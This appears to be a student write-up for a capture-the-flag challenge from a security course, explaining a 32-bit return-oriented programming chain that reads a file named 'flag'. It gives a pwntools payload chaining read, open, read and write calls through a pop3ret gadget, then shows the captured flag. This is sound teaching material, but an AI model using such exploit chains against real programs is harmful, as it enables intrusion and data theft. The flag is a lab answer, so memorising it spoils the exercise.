Question is:
`Call:
    open("flag", 0, 0);
    read(3, global_variable_addr, size);
    write(1, global_variable_addr, size);`
However we do not have "flag" in any of the registers or build in functions, and we cannot send 'flag' through pintool. Now we have to use our user input to put 'flag' into the payload. In that case we will be doing a extra `read` before `open("flag", 0, 0);`  and we use that read to give open first argv "flag".
```
    cyclic(offset),
    p32(read_plt_addr),
    p32(pop3ret),    # return into gadget to set args for read
    p32(0),         # fd = 0 (stdin)
    p32(bss_addr),   # buf = .bss
    p32(5),          # exactly how many byte in flag\x00
```
We use elf.bss() which is the buffer's address, so when we put flag through user input, it will store inside elf.bss()
we use 5 as in, the message we are going to send through command line is:
`p.sendline(b'flag\x00')`, where `flag\x00` is 5 bytes.
We build rest of our payload following the 32-bit convention:
```
p.sendline( flat(
    cyclic(offset),  #0x8c
    p32(read_plt_addr),
    p32(pop3ret),    # return into gadget to set args for read
    p32(0),         # fd = 0 (stdin)
    p32(bss_addr),   # buf = .bss
    p32(5),          # exactly how many byte in flag\x00

    # open("flag", 0, 0);

    p32(open_plt_addr),
    p32(pop3ret),
    p32(bss_addr),
    p32(0),
    p32(0),
    # read(3, global_variable_addr, size);
    p32(read_plt_addr),
    p32(pop3ret),
    p32(3),
    p32(bss_addr),
    p32(0x100),
    # write(1, global_variable_addr, size);
    p32(write_plt_addr),
    p32(pop3ret),
    p32(1),
    p32(bss_addr),
    p32(0x100),
    p32(exit_addr)
    )
)
```

Notice here that we also need to use `p.sendline(b'flag\x00')` to send the `flag` argv, manual input does not work. And the trick here is that, if you send it too early, the program will break in the first `read()` operation, remember to use `time.sleep()` to wait for payload send into the program, then send `flag\x00`.
We should see something like this:
```
Hello aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaazaabbaabcaabdaabeaabfaabgaabhaabiaabjaab\x80\x83\x04\x89\x86\x04!
cs6332{N0W_Y0U_C4N_0p3n_r3aD_wR1t3}
\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00
```